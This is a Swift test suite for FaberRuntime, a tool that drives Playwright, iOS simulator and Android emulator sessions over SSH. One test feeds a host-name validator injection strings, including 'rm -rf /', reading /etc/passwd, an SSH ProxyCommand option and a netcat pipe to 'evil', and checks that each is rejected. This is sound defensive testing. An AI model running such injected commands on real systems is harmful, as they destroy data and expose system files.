import FaberRuntime
import Foundation
import Testing

// MARK: - Deterministic Mock Command Executor

final class MockCommandExecutor: RuntimeCommandExecutor, @unchecked Sendable {
    private let lock = NSLock()
    private(set) var executedSpecs: [RuntimeCommandSpec] = []
    private let handler: (RuntimeCommandSpec) -> RuntimeCommandOutput

    init(handler: @escaping (RuntimeCommandSpec) -> RuntimeCommandOutput) {
        self.handler = handler
    }

    func execute(_ spec: RuntimeCommandSpec) throws -> RuntimeCommandOutput {
        lock.lock()
        executedSpecs.append(spec)
        lock.unlock()
        return handler(spec)
    }
}

@Suite("FaberRuntime Adapters, Security Sanitization & SessionManager Tests")
struct LiveAdaptersAndManagerTests {
    // MARK: - Security & SSH Wrapping

    @Test("SSHCommandBuilder rejects option injection and shell metacharacters")
    func remoteHostSanitization() {
        let maliciousHosts = [
            "-oProxyCommand=id",
            "host; rm -rf /",
            "host && whoami",
            "host$(cat /etc/passwd)",
            "host`id`",
            "host | nc evil 4444",
            "host\nnewline",
            "",
        ]
        for bad in maliciousHosts {
            #expect(throws: LiveRuntimeError.self) {
                _ = try RuntimeInputSanitizer.validateRemoteHost(bad)
            }
        }

        let valid = try? RuntimeInputSanitizer.validateRemoteHost("macmini-002.local")
        #expect(valid == "macmini-002.local")
    }

    @Test("SSHCommandBuilder wraps remote commands with BatchMode=yes and strict POSIX single quoting")
    func sshCommandWrapping() throws {
        let local = RuntimeCommandSpec(
            executable: "xcrun",
            arguments: ["simctl", "openurl", "booted", "gravitas://chat/O'Brien?q=1"]
        )
        let wrapped = try SSHCommandBuilder.wrap(local, host: "build-mini")
        #expect(wrapped.executable == "/usr/bin/ssh")
        #expect(wrapped.arguments.prefix(6) == ["-o", "BatchMode=yes", "-o", "ConnectTimeout=8", "--", "build-mini"])
        let remoteCmd = wrapped.arguments[6]
        #expect(remoteCmd.contains("'xcrun'"))
        #expect(remoteCmd.contains("'gravitas://chat/O'\\''Brien?q=1'"))
    }

    // MARK: - Tier 1 Adapter Command Construction

    @Test("WebLiveAdapter constructs safe Playwright node argv payload with theme & viewport and SSH wrapping")
    func webAdapterCommandBuilder() throws {
        let adapter = WebLiveAdapter(executor: MockCommandExecutor { _ in RuntimeCommandOutput(exitCode: 0) })
        let local = try adapter.buildPlaywrightActionCommand(
            url: "http://127.0.0.1:5173/settings?theme=dark",
            theme: .dark,
            viewportWidth: 841,
            viewportHeight: 841,
            actionPayload: ["kind": "tap", "target": "#save-btn"],
            outputPath: "/tmp/shot.png",
            host: nil
        )
        #expect(local.executable == "node")
        #expect(local.arguments.count == 3)
        #expect(local.arguments[0] == "-e")
        #expect(local.arguments[1].contains("JSON.parse(process.argv[1])"))

        let payloadData = Data(local.arguments[2].utf8)
        let decoded = try JSONSerialization.jsonObject(with: payloadData) as? [String: Any]
        #expect(decoded?["colorScheme"] as? String == "dark")
        #expect(decoded?["outputPath"] as? String == "/tmp/shot.png")
        let viewport = decoded?["viewport"] as? [String: Int]
        #expect(viewport?["width"] == 841)
        #expect(viewport?["height"] == 841)

        let remote = try adapter.buildPlaywrightActionCommand(
            url: "http://127.0.0.1:5173/home",
            theme: .light,
            viewportWidth: 1440,
            viewportHeight: 900,
            actionPayload: ["kind": "navigate"],
            outputPath: nil,
            host: "remote-mini"
        )
        #expect(remote.executable == "/usr/bin/ssh")
        #expect(remote.arguments.contains("remote-mini"))
    }

    @Test("IOSLiveAdapter builds simctl appearance, openurl, screenshot, idb input, and remote SSH commands")
    func iosAdapterCommandBuilders() throws {
        let adapter = IOSLiveAdapter(executor: MockCommandExecutor { _ in RuntimeCommandOutput(exitCode: 0) })

        let appearance = try adapter.buildAppearanceCommand(device: "booted", theme: .dark, host: nil)
        #expect(appearance.executable == "xcrun")
        #expect(appearance.arguments == ["simctl", "ui", "booted", "appearance", "dark"])

        let openURL = try adapter.buildOpenURLCommand(device: "1234-ABCD", url: "gravitas://settings", host: "remote-mini")
        #expect(openURL.executable == "/usr/bin/ssh")
        #expect(openURL.arguments.last?.contains("'simctl' 'openurl' '1234-ABCD' 'gravitas://settings'") == true)

        let tap = try adapter.buildIDBInputCommand(device: "1234-ABCD", action: .tap(x: 120.4, y: 340.6, target: nil), host: nil)
        #expect(tap.executable == "idb")
        #expect(tap.arguments == ["ui", "tap", "120", "341", "--udid", "1234-ABCD"])

        let shot = try adapter.buildScreenshotCommand(device: "booted", outputPath: "-", host: "remote-mini")
        #expect(shot.executable == "/usr/bin/ssh")
        #expect(shot.arguments.last?.contains("'screenshot' '-'") == true)
    }

    @Test("AndroidLiveAdapter builds deep-link, dark mode, foldable posture, escaped text input, and screencap commands")
    func androidAdapterCommandBuilders() throws {
        let adapter = AndroidLiveAdapter(executor: MockCommandExecutor { _ in RuntimeCommandOutput(exitCode: 0) })

        let nav = try adapter.buildDeepLinkCommand(device: "emulator-5554", url: "mochie://home?theme=dark", host: nil)
        #expect(nav.executable == "adb")
        #expect(nav.arguments == ["-s", "emulator-5554", "shell", "am", "start", "-W", "-a", "android.intent.action.VIEW", "-d", "mochie://home?theme=dark"])

        let dark = try adapter.buildThemeCommand(device: "emulator-5554", theme: .dark, host: nil)
        #expect(dark.arguments == ["-s", "emulator-5554", "shell", "cmd", "uimode", "night", "yes"])

        let unfolded = try adapter.buildPostureCommand(device: "emulator-5554", posture: .unfolded, host: "remote-mini")
        #expect(unfolded.executable == "/usr/bin/ssh")
        #expect(unfolded.arguments.last?.contains("'cmd' 'device_state' 'state' '2'") == true)

        let halfOpen = try adapter.buildPostureCommand(device: nil, posture: .halfOpen, host: nil)
        #expect(halfOpen.arguments == ["shell", "cmd", "device_state", "state", "1"])

        let typeCmd = try adapter.buildInputCommand(device: "emulator-5554", action: .type(text: "Hello; world & $HOME", target: nil), host: nil)
        #expect(typeCmd.arguments == ["-s", "emulator-5554", "shell", "input", "text", "Hello\\;%sworld%s\\&%s\\$HOME"])

        let screencap = try adapter.buildScreencapCommand(device: "emulator-5554", host: "remote-mini")
        #expect(screencap.executable == "/usr/bin/ssh")
        #expect(screencap.arguments.last?.contains("'exec-out' 'screencap' '-p'") == true)
    }

    // MARK: - LiveSessionManager Orchestration

    @Test("LiveSessionManager orchestrates status, start, route, posture, captureMatrix, flow, and stop")
    func sessionManagerEndToEndOrchestration() throws {
        let fakePNG = Data([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A])
        let mock = MockCommandExecutor { spec in
            if spec.executable == "which" {
                return RuntimeCommandOutput(exitCode: 0, stdoutString: "/usr/local/bin/\(spec.arguments.first ?? "tool")\n")
            }
            if spec.executable == "adb" && spec.arguments.contains("screencap") {
                return RuntimeCommandOutput(exitCode: 0, stdout: fakePNG, stderr: Data())
            }
            return RuntimeCommandOutput(exitCode: 0, stdoutString: "ok\n")
        }

        let tmp = FileManager.default.temporaryDirectory
            .appendingPathComponent("faber-mgr-\(UUID().uuidString)", isDirectory: true)
        defer { try? FileManager.default.removeItem(at: tmp) }
        let sessionsFile = tmp.appendingPathComponent("sessions.json")
        let outDir = tmp.appendingPathComponent("captures", isDirectory: true)

        let manager = LiveSessionManager(executor: mock, sessionsFileURL: sessionsFile)

        // 1. Status across all 7 platforms
        let status = try manager.status()
        #expect(status.capabilities.count == 7)
        let implementedPlatforms = Set(status.capabilities.filter(\.implemented).map(\.platform))
        #expect(implementedPlatforms == [.web, .ios, .android])

        // 2. Start Android foldable session
        let session = try manager.start(
            platform: .android,
            options: LiveStartOptions(device: "emulator-5554", posture: .unfolded)
        )
        #expect(session.platform == .android)
        #expect(session.posture == .unfolded)
        #expect(manager.activeSession(for: .android)?.sessionId == session.sessionId)

        // 3. Navigate & capture matrix
        let manifest = RouteManifest.starter(app: "Gravitas", deepLinkScheme: "gravitas")
        let matrix = try manager.captureMatrix(
            manifest: manifest,
            routeSelector: "home",
            platforms: [.android],
            themes: [.light, .dark],
            fixture: "Populated",
            outputDirectory: outDir
        )
        #expect(matrix.ok)
        #expect(matrix.captures.count == 2)
        #expect(matrix.captures.allSatisfy { $0.bytes == fakePNG.count })

        // 4. Run declarative flow
        let flowReport = try manager.runFlow(
            manifest: manifest,
            flowId: "foldable-posture-check",
            platform: .android,
            outputDirectory: outDir
        )
        #expect(flowReport.ok)
        #expect(flowReport.steps.count == 1)
        #expect(flowReport.steps[0].action == "posture")

        // 5. Stop session
        let stopReceipt = try manager.stop(platform: .android)
        #expect(stopReceipt.ok)
        #expect(manager.activeSession(for: .android) == nil)
    }

    @Test("Phase 2 and Phase 3 stub adapters report capability status and throw adapterNotImplemented on start")
    func stubAdaptersBehavior() {
        let mock = MockCommandExecutor { _ in RuntimeCommandOutput(exitCode: 1, stdoutString: "") }
        let manager = LiveSessionManager(executor: mock)
        for platform in [LivePlatform.linux, .macos, .harmony, .windows] {
            #expect(throws: LiveRuntimeError.self) {
                _ = try manager.start(platform: platform)
            }
        }
    }
}
